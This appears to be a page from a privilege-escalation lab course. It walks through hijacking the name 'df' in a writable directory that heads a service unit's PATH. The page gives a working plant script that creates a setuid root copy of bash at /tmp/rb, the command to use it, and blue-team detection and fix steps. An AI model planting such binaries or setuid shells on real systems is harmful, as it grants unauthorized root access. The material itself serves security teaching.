# C04 · Station D — Service PATH · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Previous:** [[C04-Station-C-Sudo-Wrapper-PATH]] · **Next:** [[C04-Station-E-Etc-Environment]]
> **Host:** `hollow-ops-01` (`target-path`)
> **Target:** `/etc/systemd/system/rtr-disk.service`
> **In one line:** the unit sets `PATH=/opt/svc/bin:/usr/bin:/bin` and the program calls `df`. A root loop applies that `PATH` every 20 seconds.

---

## 1. Mission brief

There is a service file for a disk check. Docker does not boot systemd, so a root program on this host reads that file and does the two things systemd would do: set the unit `PATH`, then run `ExecStart`. You still do not edit the service script. You win the name `df`.

## 2. Recon

```bash
cat /etc/systemd/system/rtr-disk.service
cat /opt/svc/disk-status.sh
ls -ld /opt/svc/bin
ps -ef | grep rtr-unit-runner
```

The unit contains:

```ini
Environment=PATH=/opt/svc/bin:/usr/bin:/bin
ExecStart=/opt/svc/disk-status.sh
```

The script calls `df` with no slash. `/opt/svc/bin` is mode `0777`. `rtr-unit-runner` is the clock. It wakes about every 20 seconds.

## 3. The flaw

The privileged `PATH` is written in the unit, not in your shell. The first directory is writable. The short name `df` is resolved there before `/usr/bin/df`.

## 4. The exploit — see it first

```mermaid
flowchart LR
    A["<b>Unit PATH</b><br/>/opt/svc/bin first"] --> B["<b>Your df</b><br/>copies bash to /tmp/rb"]
    B --> C["<b>runner tick</b><br/>about 20 seconds"]
    C --> D["<b>uid=0</b><br/>/tmp/rb -p"]
    classDef attack fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    classDef root fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
    class A,B,C attack
    class D root
```

```bash
cat > /opt/svc/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /opt/svc/bin/df
```

Wait about 20 seconds. Then:

```bash
/tmp/rb -p
cat /root/flag.txt
```

## 5. Why it works

`rtr-unit-runner` reads `Environment=PATH` and runs `/opt/svc/disk-status.sh` with that `PATH`, as root. The script's `df` is your file. The shell the tick started is gone when the tick ends, which is why the plant copies `/bin/bash` to `/tmp/rb` first.

## 6. Pitfalls

- `systemctl start rtr-disk` does nothing useful here. systemd is not the process that runs the unit. The runner is.
- Running your `df` by hand shows that the script works. The root run happens on the tick. Check the timestamp on `/tmp/rb`.
- Naming the file `DF` or `df.sh` misses. The script looks up the exact name `df`.

## 7. Blue team: detect

```bash
grep -R 'Environment=PATH' /etc/systemd/system
find /opt/svc/bin -type f -ls
```

A unit `PATH` that starts with a writable directory is the finding.

## 8. Blue team: fix

In `disk-status.sh`, call `/usr/bin/df`. Delete `Environment=PATH`, or point it only at root-owned directories mode `0755`. `chmod 755 /opt/svc/bin` and `chown root:root /opt/svc/bin`.

## 9. What you learned

A service file is another place a privileged `PATH` hides. The clock can be systemd on a real host, or a loop that obeys the unit. The lookup is the same. One more file can set that `PATH` for a login-style job: [[C04-Station-E-Etc-Environment]].
